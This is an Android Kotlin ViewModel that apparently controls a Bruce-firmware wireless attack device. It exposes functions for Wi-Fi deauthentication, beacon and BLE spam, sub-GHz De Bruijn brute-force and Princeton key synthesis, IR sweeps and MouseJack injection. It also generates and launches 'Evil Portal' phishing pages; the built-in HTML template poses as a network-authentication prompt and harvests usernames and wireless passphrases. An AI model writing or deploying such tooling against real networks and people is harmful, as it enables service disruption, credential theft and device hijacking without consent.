package com.bai.studio.ui.viewmodel

import androidx.lifecycle.ViewModel
import androidx.lifecycle.viewModelScope
import com.bai.studio.ble.ActiveTransport
import com.bai.studio.ble.BruceProtocol
import com.bai.studio.ble.BruceTransportMultiplexer
import com.bai.studio.ble.DeviceFileSystem
import com.bai.studio.ble.WiFiNetwork
import com.bai.studio.ble.WifiConnectionState
import com.bai.studio.data.SettingsStore
import com.bai.studio.domain.model.IrPayloadGenerator
import com.bai.studio.domain.model.SubGhzPayloadGenerator
import dagger.hilt.android.lifecycle.HiltViewModel
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.SharingStarted
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.flow.map
import kotlinx.coroutines.flow.stateIn
import kotlinx.coroutines.launch
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import javax.inject.Inject

@HiltViewModel
class WirelessOpsViewModel @Inject constructor(
    private val bruceProtocol: BruceProtocol,
    private val transportMultiplexer: BruceTransportMultiplexer,
    private val fileSystem: DeviceFileSystem,
    settingsStore: SettingsStore
) : ViewModel() {

    val externalNrf24Enabled: StateFlow<Boolean> = settingsStore.externalNrf24Enabled
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5000), false)

    enum class OpsSubTab(val label: String) {
        WIFI("Wi-Fi / Portal"),
        SUBGHZ("Sub-GHz & IR"),
        NRF24("nRF24 2.4G"),
        HARDWARE("LED & Console")
    }

    data class ConsoleEntry(
        val id: String = java.util.UUID.randomUUID().toString(),
        val timestamp: String = SimpleDateFormat("HH:mm:ss", Locale.US).format(Date()),
        val source: String,
        val message: String,
        val isError: Boolean = false
    )

    val activeTransport: StateFlow<ActiveTransport> = transportMultiplexer.activeTransport
    val wifiConnectionState: StateFlow<WifiConnectionState> = transportMultiplexer.wifiConnectionState

    val wifiNetworks: StateFlow<List<WiFiNetwork>> = bruceProtocol.wifiNetworks
        .map { nets -> nets.sortedByDescending { it.rssi } }
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5000), emptyList())

    private val _selectedTab = MutableStateFlow(OpsSubTab.WIFI)
    val selectedTab: StateFlow<OpsSubTab> = _selectedTab.asStateFlow()

    private val _portalFiles = MutableStateFlow<List<String>>(emptyList())
    val portalFiles: StateFlow<List<String>> = _portalFiles.asStateFlow()

    private val _isBusy = MutableStateFlow(false)
    val isBusy: StateFlow<Boolean> = _isBusy.asStateFlow()

    private val _statusBanner = MutableStateFlow<String?>(null)
    val statusBanner: StateFlow<String?> = _statusBanner.asStateFlow()

    private val _errorBanner = MutableStateFlow<String?>(null)
    val errorBanner: StateFlow<String?> = _errorBanner.asStateFlow()

    private val _consoleLogs = MutableStateFlow<List<ConsoleEntry>>(emptyList())
    val consoleLogs: StateFlow<List<ConsoleEntry>> = _consoleLogs.asStateFlow()

    init {
        viewModelScope.launch {
            bruceProtocol.rfActivity.collect { event ->
                appendLog("RF", event)
            }
        }
        viewModelScope.launch {
            transportMultiplexer.webSocketMessages.collect { frame ->
                appendLog("WS", frame)
            }
        }
        loadPortals()
    }

    fun selectTab(tab: OpsSubTab) {
        _selectedTab.value = tab
    }

    fun clearBanners() {
        _statusBanner.value = null
        _errorBanner.value = null
    }

    fun clearConsole() {
        _consoleLogs.value = emptyList()
    }

    fun scanWifi() {
        runAction("Wi-Fi Scan") {
            val result = bruceProtocol.scanWiFi()
            if (result.isSuccess) {
                val count = result.getOrNull()?.size ?: 0
                "Discovered $count access point(s)"
            } else {
                throw (result.exceptionOrNull() ?: IllegalStateException("Wi-Fi scan failed"))
            }
        }
    }

    fun scanHardwareBle() {
        runAction("T-Embed BLE Scan") {
            val output = bruceProtocol.scanBle().getOrThrow()
            output.ifBlank { "T-Embed BLE scan complete" }
        }
    }

    fun stopBleScan() {
        runAction("Stop BLE Scan") {
            bruceProtocol.stopBleScan().getOrThrow()
            "BLE scan stopped"
        }
    }

    fun deauthWifi(network: WiFiNetwork) {
        deauthBssid(network.bssid, network.channel)
    }

    fun deauthBssid(bssid: String, channel: Int? = null) {
        runAction("Deauth $bssid") {
            val result = bruceProtocol.deauthWiFi(bssid, channel)
            result.getOrThrow()
            "Deauth targeting $bssid started"
        }
    }

    fun startBeaconSpam(ssid: String? = null) {
        runAction("Beacon Spam") {
            bruceProtocol.beaconSpam(ssid = ssid, stop = false).getOrThrow()
            if (ssid.isNullOrBlank()) "Beacon spam started (random SSIDs)" else "Beacon spam started ($ssid)"
        }
    }

    fun stopBeaconSpam() {
        runAction("Stop Beacon") {
            bruceProtocol.beaconSpam(stop = true).getOrThrow()
            "Beacon spam stopped"
        }
    }

    fun stopWifiAttacks() {
        runAction("Stop Wi-Fi Attacks") {
            bruceProtocol.stopWifiAttacks().getOrThrow()
            "Wi-Fi radio attacks stopped"
        }
    }

    fun loadPortals() {
        viewModelScope.launch {
            val listResult = fileSystem.listDirectory("/sdcard/portals")
            if (listResult.isSuccess) {
                _portalFiles.value = listResult.getOrNull().orEmpty()
                    .filter { !it.isDirectory && (it.name.endsWith(".html", true) || it.name.endsWith(".htm", true)) }
                    .map { it.name }
                    .sorted()
            }
        }
    }

    fun launchEvilPortal(portalName: String) {
        runAction("Launch Evil Portal") {
            bruceProtocol.startEvilPortal(portalName).getOrThrow()
            "Evil Portal active: $portalName"
        }
    }

    fun stopEvilPortal() {
        runAction("Stop Evil Portal") {
            bruceProtocol.stopEvilPortal().getOrThrow()
            "Evil Portal stopped"
        }
    }

    fun deployCustomPortal(
        portalName: String,
        heading: String = "Network Authentication Required",
        prompt: String = "Enter wireless passphrase to restore connectivity.",
        customHtml: String? = null,
        launchAfterSave: Boolean = false
    ) {
        runAction("Deploy Evil Portal") {
            val sanitizedBase = portalName
                .trim()
                .removeSuffix(".html")
                .removeSuffix(".htm")
                .replace(Regex("[^A-Za-z0-9_-]"), "_")
                .trim('_')
                .ifEmpty { "custom_portal" }
            val fileName = "$sanitizedBase.html"
            val path = "/sdcard/portals/$fileName"

            val html = customHtml?.takeIf { it.isNotBlank() } ?: buildCaptivePortalHtml(heading, prompt)
            fileSystem.createDirectory("/sdcard/portals")
            fileSystem.writeFile(path, html).getOrThrow()
            loadPortals()

            if (launchAfterSave) {
                bruceProtocol.startEvilPortal(fileName).getOrThrow()
                "Saved & launched portal: $fileName"
            } else {
                "Portal saved to $path"
            }
        }
    }

    fun startBleSpam(preset: String = "ios") {
        runAction("BLE Spam") {
            val cmd = BruceProtocol.buildBleSpamCommand(preset)
            bruceProtocol.executeCommand(cmd).getOrThrow()
            "BLE advertising spam ($preset) started"
        }
    }

    fun stopBleSpam() {
        runAction("Stop BLE Spam") {
            bruceProtocol.executeCommand("ble_spam stop").getOrThrow()
            "BLE spam stopped"
        }
    }

    fun generateAndTransmitDeBruijn(
        protocol: SubGhzPayloadGenerator.DeBruijnProtocol,
        frequencyHz: Long,
        transmitImmediately: Boolean
    ) {
        runAction("De Bruijn ${protocol.displayName}") {
            val content = SubGhzPayloadGenerator.buildDeBruijnSubContent(
                protocol = protocol,
                frequencyHz = frequencyHz
            )
            val freqMhz = String.format(Locale.US, "%.2f", frequencyHz / 1_000_000.0).replace('.', '_')
            val path = "/sdcard/subghz/debruijn_${protocol.id}_${freqMhz}mhz.sub"
            fileSystem.createDirectory("/sdcard/subghz")
            fileSystem.writeFile(path, content).getOrThrow()

            if (transmitImmediately) {
                bruceProtocol.transmitSubGhz(path).getOrThrow()
                "Transmitted ${protocol.displayName} sweep (${protocol.totalCombinations} codes)"
            } else {
                "Saved sweep to $path"
            }
        }
    }

    fun generateAndTransmitPrinceton(
        hexCode: String,
        frequencyHz: Long,
        teUs: Int,
        transmitImmediately: Boolean
    ) {
        runAction("Princeton Key Synth") {
            val cleanHex = hexCode.uppercase().replace(Regex("[^0-9A-F]"), "").takeLast(6).padStart(6, '0')
            val content = SubGhzPayloadGenerator.buildPrincetonKeySubContent(
                hexCode = cleanHex,
                frequencyHz = frequencyHz,
                teUs = teUs
            )
            val path = "/sdcard/subghz/princeton_${cleanHex}.sub"
            fileSystem.createDirectory("/sdcard/subghz")
            fileSystem.writeFile(path, content).getOrThrow()

            if (transmitImmediately) {
                bruceProtocol.transmitSubGhz(path).getOrThrow()
                "Transmitted Princeton key 0x$cleanHex"
            } else {
                "Saved Princeton key to $path"
            }
        }
    }

    fun generateAndTransmitIrSweep(
        target: IrPayloadGenerator.SweepTarget,
        transmitImmediately: Boolean
    ) {
        runAction("IR Sweep (${target.displayName})") {
            val content = IrPayloadGenerator.buildUniversalIrContent(target)
            val path = "/sdcard/ir/universal_${target.id}.ir"
            fileSystem.createDirectory("/sdcard/ir")
            fileSystem.writeFile(path, content).getOrThrow()

            if (transmitImmediately) {
                bruceProtocol.transmitInfrared(path).getOrThrow()
                "Launched IR sweep: ${target.displayName} ($path)"
            } else {
                "Saved IR sweep (${target.displayName}) to $path"
            }
        }
    }

    fun scanSubGhz(frequencyHz: Long? = null) {
        runAction("Sub-GHz Scan") {
            val output = bruceProtocol.scanSubGhz(frequencyHz).getOrThrow()
            output.ifBlank { "Sub-GHz scan complete" }
        }
    }

    fun stopSubGhz() {
        runAction("Stop Sub-GHz") {
            bruceProtocol.stopSubGhz().getOrThrow()
            "Sub-GHz RX stopped"
        }
    }

    fun scanInfrared() {
        runAction("IR Receive") {
            val output = bruceProtocol.scanInfrared().getOrThrow()
            output.ifBlank { "IR receiver scan complete" }
        }
    }

    fun scanNfc() {
        runAction("NFC Scan") {
            val output = bruceProtocol.scanNfc().getOrThrow()
            output.ifBlank { "NFC scan complete" }
        }
    }

    fun scanRfid() {
        runAction("RFID Scan") {
            val output = bruceProtocol.scanRfid().getOrThrow()
            output.ifBlank { "RFID scan complete" }
        }
    }

    fun readIButton() {
        runAction("iButton Read") {
            val output = bruceProtocol.readIButton().getOrThrow()
            output.ifBlank { "iButton read complete" }
        }
    }

    fun scanNrf24() {
        runAction("nRF24 2.4G Scan") {
            val output = bruceProtocol.scanNrf24().getOrThrow()
            output.ifBlank { "nRF24 2.4 GHz spectrum scan complete" }
        }
    }

    fun sniffNrf24(channel: Int? = null) {
        runAction("nRF24 Sniff") {
            val output = bruceProtocol.sniffNrf24(channel).getOrThrow()
            output.ifBlank { "nRF24 sniffer started${channel?.let { " on ch $it" } ?: ""}" }
        }
    }

    fun attackNrf24(address: String) {
        runAction("MouseJack $address") {
            val output = bruceProtocol.attackNrf24(address).getOrThrow()
            output.ifBlank { "MouseJack injection launched against $address" }
        }
    }

    fun stopNrf24() {
        runAction("Stop nRF24") {
            bruceProtocol.executeCommand("nrf24 stop").getOrThrow()
            "nRF24 operation stopped"
        }
    }

    fun setLedColor(red: Int, green: Int, blue: Int, index: Int? = null) {
        runAction("LED RGB") {
            bruceProtocol.setLed(red, green, blue, index).getOrThrow()
            val target = index?.let { "LED #$it" } ?: "All LEDs"
            "$target set to RGB($red, $green, $blue)"
        }
    }

    fun executeRawCommand(command: String) {
        val trimmed = command.trim()
        if (trimmed.isEmpty()) return
        appendLog("CMD", "> $trimmed")
        runAction("CLI") {
            val result = bruceProtocol.executeCommand(trimmed)
            val output = result.getOrThrow()
            if (output.isNotBlank()) {
                appendLog("OUT", output)
            }
            "Executed: $trimmed"
        }
    }

    private fun runAction(label: String, block: suspend () -> String) {
        viewModelScope.launch {
            _isBusy.value = true
            _errorBanner.value = null
            _statusBanner.value = null
            try {
                val summary = block()
                _statusBanner.value = summary
                appendLog(label, summary)
            } catch (e: kotlinx.coroutines.CancellationException) {
                throw e
            } catch (e: Exception) {
                val msg = e.message ?: "$label failed"
                _errorBanner.value = msg
                appendLog(label, msg, isError = true)
            } finally {
                _isBusy.value = false
            }
        }
    }

    private fun appendLog(source: String, message: String, isError: Boolean = false) {
        val clean = message.trim()
        if (clean.isEmpty()) return
        val entry = ConsoleEntry(source = source, message = clean, isError = isError)
        _consoleLogs.value = (_consoleLogs.value + entry).takeLast(120)
    }

    private fun buildCaptivePortalHtml(heading: String, prompt: String): String {
        val safeHeading = escapeHtml(heading)
        val safePrompt = escapeHtml(prompt)
        return """
            <!DOCTYPE html>
            <html lang="en">
            <head>
              <meta charset="utf-8" />
              <meta name="viewport" content="width=device-width,initial-scale=1" />
              <title>$safeHeading</title>
              <style>
                body{font-family:system-ui,sans-serif;background:#111827;color:#f3f4f6;display:flex;align-items:center;justify-content:center;min-height:100vh;margin:0;padding:16px}
                .card{background:#1f2937;padding:24px;border-radius:12px;max-width:380px;width:100%;box-shadow:0 12px 32px rgba(0,0,0,.4)}
                h1{font-size:1.25rem;margin:0 0 8px}
                p{font-size:.9rem;color:#9ca3af;margin:0 0 16px}
                input{width:100%;box-sizing:border-box;padding:12px;border-radius:8px;border:1px solid #374151;background:#111827;color:#fff;margin-bottom:12px}
                button{width:100%;padding:12px;border:0;border-radius:8px;background:#f97316;color:#fff;font-weight:700;cursor:pointer}
              </style>
            </head>
            <body>
              <div class="card">
                <h1>$safeHeading</h1>
                <p>$safePrompt</p>
                <form action="/post" method="POST">
                  <input type="text" name="email" placeholder="Account / Username" />
                  <input type="password" name="password" placeholder="Passphrase" required />
                  <button type="submit">Continue</button>
                </form>
              </div>
            </body>
            </html>
        """.trimIndent()
    }

    private fun escapeHtml(text: String): String =
        text.replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace("\"", "&quot;")
}
